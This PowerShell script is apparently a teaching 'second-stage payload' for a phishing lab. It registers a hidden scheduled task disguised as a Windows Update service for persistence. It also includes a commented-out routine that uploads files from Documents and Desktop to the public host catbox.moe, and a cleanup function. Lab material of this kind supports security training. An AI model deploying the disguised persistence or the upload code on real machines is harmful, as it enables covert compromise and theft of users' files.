<#
.SYNOPSIS
    Corrected second-stage payload for phishing lab.
    Demonstrates persistence and exfiltration with proper error handling.
.NOTES
    Author: Lab Instructor
    Purpose: Educational - Use only in controlled environments.
#>

# ----------------------------------------------------------------------
# CONFIGURATION - Change these to match your lab setup
# ----------------------------------------------------------------------
$exfilServer = "http://your-lab-server:8080"   # Leave as-is if using catbox.moe
$taskName    = "WindowsUpdateTask"              # Persistence task name
# ----------------------------------------------------------------------

Write-Host "[Simulation] PowerShell payload started." -ForegroundColor Cyan

# ----------------------------------------------------------------------
# FUNCTION: Persistence via Scheduled Task (Corrected)
# ----------------------------------------------------------------------
function Setup-Persistence {
    Write-Host "[Simulation] Creating persistence mechanism..." -ForegroundColor Yellow

    # Create a trigger that runs daily at 09:00 and repeats every hour for 24 hours
    $startTime = (Get-Date "09:00").ToString("HH:mm")
    $trigger = New-ScheduledTaskTrigger -Once -At $startTime `
        -RepetitionInterval (New-TimeSpan -Hours 1) `
        -RepetitionDuration (New-TimeSpan -Days 1)

    # Action: run a benign PowerShell command (replace with actual payload if desired)
    $action = New-ScheduledTaskAction -Execute "powershell.exe" `
        -Argument "-WindowStyle Hidden -Command `"Write-Host 'Persistence check'`""

    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries

    # Register the task
    try {
        Register-ScheduledTask -TaskName $taskName `
            -Action $action `
            -Trigger $trigger `
            -Settings $settings `
            -Description "Windows Update Service" `
            -Force
        Write-Host "[Simulation] Scheduled task '$taskName' created." -ForegroundColor Green
    }
    catch {
        Write-Warning "[Simulation] Failed to create scheduled task: $_"
    }

    # Optional event log (requires admin rights) – commented out to avoid errors
    # if (-not [System.Diagnostics.EventLog]::SourceExists("Windows Update")) {
    #     New-EventLog -LogName Application -Source "Windows Update"
    # }
    # Write-EventLog -LogName Application -Source "Windows Update" -EventId 1000 -EntryType Information `
    #     -Message "Windows Update task registered successfully." -ErrorAction SilentlyContinue
}

# ----------------------------------------------------------------------
# FUNCTION: Simulate File Exfiltration (with robust paths)
# ----------------------------------------------------------------------
function Simulate-Exfiltration {
    Write-Host "[Simulation] Starting file exfiltration..." -ForegroundColor Yellow

    # Use reliable paths
    $documents = [Environment]::GetFolderPath("MyDocuments")
    $desktop   = [Environment]::GetFolderPath("Desktop")

    $sampleFiles = @(
        "$documents\sample.docx",
        "$desktop\notes.txt"
    )

    # Create sample files if they don't exist
    if (-not (Test-Path $sampleFiles[0])) {
        "This is a sample document for phishing simulation." | Out-File $sampleFiles[0] -Encoding UTF8
        Write-Host "[Simulation] Created sample file: $($sampleFiles[0])" -ForegroundColor Gray
    }
    if (-not (Test-Path $sampleFiles[1])) {
        # Ensure Desktop directory exists (it always does, but just in case)
        $desktopPath = Split-Path $sampleFiles[1] -Parent
        if (-not (Test-Path $desktopPath)) { New-Item -ItemType Directory -Path $desktopPath -Force | Out-Null }
        "Sample notes file for exfiltration demo." | Out-File $sampleFiles[1] -Encoding UTF8
        Write-Host "[Simulation] Created sample file: $($sampleFiles[1])" -ForegroundColor Gray
    }

    # Exfiltration simulation (to catbox.moe)
    foreach ($file in $sampleFiles) {
        if (Test-Path $file) {
            $fileName = Split-Path $file -Leaf
            $fileSize = (Get-Item $file).Length
            Write-Host "[Simulation] Would exfiltrate: $fileName ($fileSize bytes)" -ForegroundColor Cyan

            # Uncomment below to actually upload to catbox.moe
            <#
            try {
                $uri = "https://catbox.moe/user/api.php"
                $boundary = [System.Guid]::NewGuid().ToString()
                $lineBreak = "`r`n"
                $contentType = "multipart/form-data; boundary=$boundary"

                $bodyLines = @(
                    "--$boundary",
                    "Content-Disposition: form-data; name=`"reqtype`"",
                    "",
                    "fileupload",
                    "--$boundary",
                    "Content-Disposition: form-data; name=`"fileToUpload`"; filename=`"$fileName`"",
                    "Content-Type: application/octet-stream",
                    "",
                    [System.IO.File]::ReadAllBytes($file),
                    "--$boundary--"
                )

                $response = Invoke-RestMethod -Uri $uri -Method Post -ContentType $contentType -Body $bodyLines
                Write-Host "[Simulation] Upload successful! File URL: $response" -ForegroundColor Green
                $response | Out-File -FilePath "$env:TEMP\exfil_urls.txt" -Append
            }
            catch {
                Write-Warning "[Simulation] Upload failed: $_"
            }
            #>
        }
    }
    Write-Host "[Simulation] Exfiltration simulation complete." -ForegroundColor Green
}

# ----------------------------------------------------------------------
# FUNCTION: Cleanup (to reset the lab)
# ----------------------------------------------------------------------
function Reset-Lab {
    Write-Host "[Cleanup] Removing scheduled task '$taskName'..." -ForegroundColor Magenta
    Unregister-ScheduledTask -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue

    Write-Host "[Cleanup] Removing sample files..." -ForegroundColor Magenta
    $documents = [Environment]::GetFolderPath("MyDocuments")
    $desktop   = [Environment]::GetFolderPath("Desktop")
    $files = @("$documents\sample.docx", "$desktop\notes.txt")
    foreach ($file in $files) {
        if (Test-Path $file) { Remove-Item $file -Force -ErrorAction SilentlyContinue }
    }
    Write-Host "[Cleanup] Lab environment reset." -ForegroundColor Green
}

# ----------------------------------------------------------------------
# MAIN EXECUTION
# ----------------------------------------------------------------------
if ($args[0] -eq "-reset") {
    Reset-Lab
    exit
}

Setup-Persistence
Simulate-Exfiltration

Write-Host "[Simulation] Payload execution finished." -ForegroundColor Cyan
